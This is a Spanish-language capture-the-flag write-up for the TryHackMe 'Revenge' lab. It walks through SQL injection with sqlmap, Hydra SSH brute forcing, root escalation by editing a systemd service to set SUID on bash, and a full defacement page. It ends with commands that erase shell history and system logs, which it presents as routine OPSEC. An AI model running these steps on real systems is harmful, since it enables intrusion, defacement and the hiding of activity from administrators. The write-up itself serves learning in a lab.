# 🦆 TryHackMe - Revenge

**Room:** Revenge  
**Dificultad:** Medium  
**Objetivo:** Acceder al servidor de Rubber Ducky Inc. y defacear la página principal (3 flags)

---

## 📌 Tabla de Contenidos
- [Reconocimiento](#reconocimiento)
- [SQL Injection](#sql-injection)
- [Ataque a SSH](#ataque-a-ssh)
- [Escalada de Privilegios](#escalada-de-privilegios)
- [Deface de la Página](#deface-de-la-página)
- [Limpieza de Huellas](#limpieza-de-huellas)
- [Flags](#flags)
- [Lecciones Aprendidas](#lecciones-aprendidas)

---

## 🔍 Reconocimiento

### Escaneo de puertos
```bash
nmap -p- --open -T4 -v 10.67.153.152
nmap -p 22,80 -sC -sV 10.67.153.152
```

**Resultados:**
- `22/tcp` - OpenSSH 8.2p1 Ubuntu
- `80/tcp` - nginx 1.18.0 (Ubuntu)

### Enumeración web
```bash
gobuster dir -u http://10.67.153.152 -w /usr/share/wordlists/dirb/common.txt -t 50
```

**Rutas encontradas:**
- `/admin` - Panel de administración
- `/login` - Login de clientes
- `/products` - Catálogo de productos
- `/contact` - Formulario de contacto
- `/static` - Archivos estáticos

---

## 💉 SQL Injection

### Descubrimiento
Probando `http://10.67.153.152/products/1'` se obtiene error `500` → vulnerable a SQLi.

### Extracción de datos con sqlmap
```bash
sqlmap -u "http://10.67.153.152/products/1" --dbms=mysql --batch --dump
```

**Base de datos `duckyinc` encontrada con tablas:**
- `user` - Usuarios del sistema (clientes)
- `system_user` - Usuarios administradores
- `product` - Productos

**Usuarios del sistema (`system_user`):**
| id | username     | email                      |
|----|--------------|----------------------------|
| 1  | server-admin | sadmin@duckyinc.org        |
| 2  | kmotley      | kmotley@duckyinc.org       |
| 3  | dhughes      | dhughes@duckyinc.org       |

### 🚩 Flag 1
De la tabla `user`, columna `credit_card` del usuario `mandrews`:
```
thm{br3ak1ng_4nd_3nt3r1ng}
```
<img width="898" height="835" alt="Captura de pantalla 2026-06-10 101654" src="https://github.com/user-attachments/assets/93e67830-9635-4f7c-93b4-c423810b667a" />

---

## 🔑 Ataque a SSH

### Fuerza bruta con Hydra
```bash
hydra -l server-admin -P /usr/share/wordlists/rockyou.txt ssh://10.67.153.152 -t 4 -V
```

**Credenciales encontradas:**
```
server-admin:inuyasha
```

### Acceso SSH
```bash
ssh server-admin@10.67.153.152
password: inuyasha
```

### 🚩 Flag 2
<img width="1329" height="811" alt="Captura de pantalla 2026-06-10 105447" src="https://github.com/user-attachments/assets/a679420b-109d-4e4f-95fc-50136820948f" />

```bash
cat /home/server-admin/flag2.txt
```
```
thm{4lm0st_th3re}
```

---

## 📈 Escalada de Privilegios

### Verificación de permisos sudo
```bash
sudo -l
```

**Resultado:** El usuario puede ejecutar comandos `systemctl` y editar `duckyinc.service` como root.

### Modificación del servicio systemd
```bash
sudoedit /etc/systemd/system/duckyinc.service
```

**Archivo modificado:**
```ini
[Service]
User=root
ExecStartPre=/bin/chmod u+s /bin/bash
```

### Recargar y reiniciar servicio
```bash
sudo /bin/systemctl daemon-reload
sudo /bin/systemctl restart duckyinc.service
```
<img width="884" height="665" alt="Captura de pantalla 2026-06-10 112802" src="https://github.com/user-attachments/assets/f61f0cd6-f864-43f8-827f-01befee0d7e3" />

### Obtener shell como root
```bash
/bin/bash -p
```
Ahora `euid=0(root)`.

### 🚩 Flag 3
```bash
find / -name "*.txt" -newer /var/www/duckyinc/templates/index.html 2>/dev/null
cat /root/flag3.txt
```
```
thm{m1ss10n_acc0mpl1sh3d}
```

---

## 🎨 Deface de la Página Principal

### Crear deface personalizado
```bash
cat > /var/www/duckyinc/templates/index.html << 'EOF'
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Hacked by DrkShdw47</title>
    <style>
        body {
            background-color: black;
            font-family: 'Courier New', monospace;
            display: flex;
            justify-content: center;
            align-items: center;
            min-height: 100vh;
            flex-direction: column;
            text-align: center;
        }
        h1 {
            color: #ff0000;
            font-size: 4rem;
            text-shadow: 0 0 10px #ff0000;
            animation: glitch 1s infinite;
        }
        @keyframes glitch {
            0%, 100% { text-shadow: 0 0 10px #ff0000; }
            50% { text-shadow: 0 0 20px #ff0000, 0 0 30px #ff0000; }
        }
        .image-container {
            margin: 30px 0;
            border: 3px solid #ff0000;
            border-radius: 15px;
            overflow: hidden;
        }
        img { max-width: 500px; height: auto; }
        p { color: #00ff00; font-size: 1.2rem; }
        .footer { position: fixed; bottom: 10px; color: #666; }
    </style>
</head>
<body>
    <h1>Hacked by DrkShdw47</h1>
    <div class="image-container">
        <img src="/static/images/hacker_image.png" alt="Hacked">
    </div>
    <p>Rubber Ducky Inc. has been compromised.</p>
    <p>Billy Joel sends his regards.</p>
    <div class="footer">#RevengeMissionComplete</div>
</body>
</html>
EOF
```

### Subir imagen desde máquina local
```bash
# Desde máquina atacante
scp amaterasu.jpg server-admin@10.67.153.152:/tmp/

# En servidor víctima (como root)
mv /tmp/amaterasu.jpg /var/www/duckyinc/static/images/hacker_image.png
```
<img width="1330" height="879" alt="Captura de pantalla 2026-06-10 115603" src="https://github.com/user-attachments/assets/246fc373-1e0e-4318-bf4b-968120ebad43" />

### Restaurar servicio original
```bash
cat > /etc/systemd/system/duckyinc.service << 'EOF'
[Unit]
Description=Gunicorn instance to serve DuckyInc Webapp
After=network.target

[Service]
User=flask-app
Group=www-data
WorkingDirectory=/var/www/duckyinc
ExecStart=/usr/local/bin/gunicorn --workers 3 --bind=unix:/var/www/duckyinc/duckyinc.sock --timeout 60 -m 007
ExecReload=/bin/kill -s HUP $MAINPID
ExecStop=/bin/kill -s TERM $MAINPID

[Install]
WantedBy=multi-user.target
EOF

systemctl daemon-reload
systemctl restart duckyinc.service
```

---

## 🧹 Limpieza de Huellas (OPSEC)

```bash
# Limpiar historial de comandos
history -c
rm -f ~/.bash_history /home/server-admin/.bash_history /root/.bash_history

# Limpiar logs del sistema
echo '' > /var/log/auth.log
echo '' > /var/log/syslog
echo '' > /var/log/nginx/access.log
echo '' > /var/log/nginx/error.log
echo '' > /var/log/wtmp
echo '' > /var/log/btmp

# Limpiar logs de systemd
journalctl --rotate
journalctl --vacuum-time=1s

# Borrar archivos temporales
rm -f /tmp/amaterasu.jpg /tmp/flag3.txt /tmp/getflag.py /tmp/copy_flag.sh
```

---

## 🏁 Flags

| Flag | Valor |
|------|-------|
| **flag1** | `thm{br3ak1ng_4nd_3nt3r1ng}` |
| **flag2** | `thm{4lm0st_th3re}` |
| **flag3** | `thm{m1ss10n_acc0mpl1sh3d}` |

---

## 📚 Lecciones Aprendidas

1. **SQL Injection** - Las rutas con parámetros numéricos pueden ser vulnerables incluso sin ver el parámetro visible en la URL.
2. **Fuerza bruta a SSH** - Diccionarios como `rockyou.txt` siguen siendo efectivos contra contraseñas débiles.
3. **Escalada vía systemd** - Tener permisos `sudoedit` sobre archivos de servicio permite escalar a root modificando `User=root` y añadiendo `ExecStartPre`.
4. **Técnica SUID** - `chmod u+s /bin/bash` permite obtener una shell como root con `bash -p`.
5. **OPSEC** - Siempre limpiar logs (`/var/log/`, `~/.bash_history`) y restaurar servicios originales después de un acceso.
6. **Deface** - Modificar las plantillas Flask/Jinja2 en `/var/www/duckyinc/templates/` permite personalizar la página web.

---

## ⚠️ Nota Legal

Este write-up es únicamente con fines educativos. Realizar ataques sin autorización explícita es ilegal. TryHackMe proporciona entornos controlados para aprender hacking ético.

---

**Misión cumplida. ¡Revenge completado! 🎩🐧**
```

